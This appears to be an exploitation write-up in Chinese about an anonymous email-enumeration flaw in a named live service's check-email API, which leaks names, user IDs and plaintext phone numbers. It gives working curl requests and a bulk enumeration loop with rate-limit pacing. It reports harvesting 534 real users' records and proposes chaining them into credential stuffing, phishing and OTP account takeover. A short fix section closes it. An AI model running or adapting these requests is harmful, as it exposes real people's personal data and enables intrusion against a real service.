# getsetup / webapi.getsetup.io —— POST /api/auth/check-email 匿名邮箱枚举 → 用户 PII 批量放大

## 1. 目标与成因

- 前端门户：`https://www.getsetup.io/`（印度站 `https://www.getsetup.in/`，与主站同一账号体系）
- 认证后端：`https://webapi.getsetup.io/`
- 利用点：`POST /api/auth/check-email`
- 该接口本应只供注册/找回流程内部使用，但：
  - 无任何鉴权（匿名可调）；
  - 无 Origin/来源绑定（`.in` 与 `.io` 两个 Origin 都能用）；
  - 实测无限速（1311 发 @~1 req/s 全 200，0 次 429）；
  - 命中即回吐明文手机号与真实姓名、内部 userId。

响应结构：

```json
{
  "message": "CHECK_EMAIL_RESULTS",
  "results": {
    "exists": true,
    "firstName": "<First>",
    "lastName": "<Last>",
    "hasPassword": false,
    "hasPhone": true,
    "isFacebook": false,
    "id": "<internalUserId>",
    "phone": "+<cc><number>",
    "country": "IN"
  }
}
```

未命中：

```json
{"message":"CHECK_EMAIL_RESULTS","results":{"exists":false,"firstName":null,"lastName":null,"hasPassword":false,"hasPhone":false,"isFacebook":false}}
```

未绑定手机号的命中（重要基线，用于判断 phone 列是不是库内原值）：

```json
{"message":"CHECK_EMAIL_RESULTS","results":{"exists":true,"firstName":"<First>","lastName":"<Last>","hasPassword":false,"hasPhone":false,"isFacebook":false,"id":"<internalUserId>","phone":null,"country":"US"}}
```

## 2. 前置条件

- 只需网络可达 `webapi.getsetup.io:443`。
- **不需要** Cookie、Token、账号、CSRF、验证码。
- 请求体必须是 `application/x-www-form-urlencoded`；JSON 会得到 `400 Bad Request`（11B）。
- 请求头建议带 `Origin: https://www.getsetup.in`（或 `https://www.getsetup.io`），两者均被接受。
- 本机有 TUN/fake-IP/全局代理时：curl 加 `--noproxy '*'`，requests 用 `trust_env=False`。
- 需要一个邮箱种子清单（本条清单来自同族目标的未鉴权导出接口，属另一 finding；也可用任何合法来源的用户邮箱列表）。

## 3. 最小复现

### 3.1 阴性基线（不存在的邮箱）

```bash
curl.exe -sk --noproxy '*' \
  -H 'Origin: https://www.getsetup.in' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=zz-none-00000@example.com' \
  --data-urlencode 'country=IN' \
  https://webapi.getsetup.io/api/auth/check-email
```

期望：`200` + `results.exists == false`、其余字段为 null/false。

### 3.2 阳性对照（已注册邮箱）

```bash
curl.exe -sk --noproxy '*' \
  -H 'Origin: https://www.getsetup.in' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=<EMAIL>' \
  --data-urlencode 'country=IN' \
  https://webapi.getsetup.io/api/auth/check-email
```

实测命中（200；值已脱敏）：

```json
{"message":"CHECK_EMAIL_RESULTS","results":{"exists":true,"firstName":"<First>","lastName":"<Last>","hasPassword":false,"hasPhone":true,"isFacebook":false,"id":"<internalUserId>","phone":"+<cc><number>","country":"IN"}}
```

### 3.3 原始请求包

```http
POST /api/auth/check-email HTTP/1.1
Host: webapi.getsetup.io
User-Agent: Mozilla/5.0
Origin: https://www.getsetup.in
Content-Type: application/x-www-form-urlencoded

email=<urlencoded-email>&country=IN
```

## 4. 形式校验（必做，避免误判）

同一请求体改 JSON：

```bash
curl.exe -sk --noproxy '*' \
  -H 'Origin: https://www.getsetup.in' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<EMAIL>"}' \
  https://webapi.getsetup.io/api/auth/check-email
```

期望 `HTTP 400 Bad Request`（11 字节）→ form-encoded 是唯一有效形式。
只发 JSON 得到 400，不代表接口不可用，是发错了。

## 5. 如何证明「泄露的是服务端真实用户数据」

1. 阴性/阳性两发结构不同（`exists:false` 时字段全 null），排除静态模板回显。
2. 非参数回显校准：所有请求固定传 `country=IN`，命中里仍出现 `country=US(9) / GB(4) / AE(1) / 空(5)`；
   `phone` 与另一独立来源的号码后 10 位可比 416 条中 380 条一致（36 条为用户改号）→ 值取自服务端存储。
3. 同会话匿名单发注册（`POST /api/auth/register/email`），返回的 `user.id` 与随后 `check-email` 回显的 `id` 一致 → 内部 userId 是真实标识。
4. 批量命中 534 条对应 534 个互不相同的 `id`，可去重、可核验规模。

## 6. 批量枚举与放大结果

```bash
# emails.txt 一行一个邮箱；结果留档便于复核与去重
while read -r e; do
  r=$(curl.exe -sk --noproxy '*' \
        -H 'Origin: https://www.getsetup.in' \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data-urlencode "email=$e" \
        --data-urlencode 'country=IN' \
        https://webapi.getsetup.io/api/auth/check-email)
  echo "{\"email\":\"$e\",\"resp\":$r}" >> results.jsonl
  echo "$r" | grep -q '"exists":true' && echo "$e" >> hits.txt
  sleep 1
done < emails.txt
```

实测规模（finding 1319）：

- 输入：1311 个线上真实用户邮箱（每请求 1 条，~1 req/s，单 Session）。
- 结果：`1311/1311` HTTP 200；`exists:true` **534 条（40.7%）**；带明文 `phone` **420 条**；
  534 个互不相同的内部 `userId`；**0 次 429 / 503 / RATE_LIMIT / 验证码挑战**。
- 即：一份邮箱清单被放大成 534 条「姓名 + 内部 userId + 明文手机号 + 国家」的主站用户清单。

> 注：早期单发阶段记录过 RATE_LIMIT，本轮 1311 发未复现。限速是否由突发/并发触发未定论——批量仍按 1 req/s 起步，遇 429 退避 5~10s，不要并发猛打。

### 6.1 跨库一致性复核（finding 1375，本端点的最强证据）

对 22 条已登记真实账号逐条 query，并与独立来源对照（24/24 请求均 200，无 Cookie / 无 Authorization）：

| 分层 | 条数 | 现象 |
|---|---|---|
| 生产管理接口跨读已知号码 | 8/8 | check-email 回显号码与该接口逐字节一致 |
| dev CMS 用户导出已知号码 | 6/6 | 同上，逐字节一致 |
| 无手机号账号 | 14/14 | `exists:true` 且 `phone:null`、`hasPhone:false` |
| dev CMS 在册但生产 MySQL 无账号 | — | `exists:false`（账号存在性 oracle 可跨库区分） |

结论：

- `phone` 列就是数据库原值，不是拼接/猜测/模板；
- 该信道**不能无中生有**新手机号——只有库内 `phone` 非空的账号才回显号码；
- 因此产出规模有硬上限，见第 8 节。

原始回显落盘：`strat.jsonl`（22 条）、`answers.jsonl`（9 条）、`pool.json`（58,940 唯一 email）。

## 7. 影响

- 任意邮箱 → 账号是否存在（用户枚举 oracle）。
- 命中即得：真实姓名、内部 userId、明文手机号、账号国家、
  登录方式位图（`hasPassword` / `isFacebook`）、手机绑定状态（`hasPhone`）。
- 组合价值：
  - 为撞库/口令喷洒筛选 `hasPassword=true 且 isFacebook=false` 的账号；
  - 为钓鱼准备实名 + 号码 + 地区信息；
  - 内部 `id` 可与其他接口的 id 语义对齐做横向关联；
  - 无速率限制 → 可对合法获取的邮箱清单做全量比对，形成可核验规模的 PII 数据集。
- 纵向：回显的明文号码可直接喂给同栈 OTP 码值 oracle（见 KB `getsetup-webapi-otp-verify-register-bruteforce-session-takeo`）做免爆破接管。

## 8. 边界（不要夸大）

- 不回密码哈希、不回 token。
- 覆盖度受源邮箱清单质量限制：命中率取决于清单里有多少是本站用户（本条 40.7%）。
- `phone` 只在用户绑定手机时回显（`hasPhone:true` 才有值），无号账号稳定返回 `null`。
  **产出上限 = 库内 `phone` 非空的账号数（本任务统计 27,782）**，
  不是全表唯一 email 数（58,940），也不是 CMS 用户表（1,483,380）；后两者中大量账号拿不到号码。
- 未验证是否存在按 IP 的长期配额；大批量前先小样本试探。

## 9. 修复建议

- `check-email` 增加会话/CSRF 或一次性 nonce，并绑定前端 Origin。
- 响应只回 `exists` 布尔值，不回姓名 / id / 手机号 / 绑定状态 / country。
- 对同来源查询做严格频控 + 验证码，命中与未命中响应长度一致。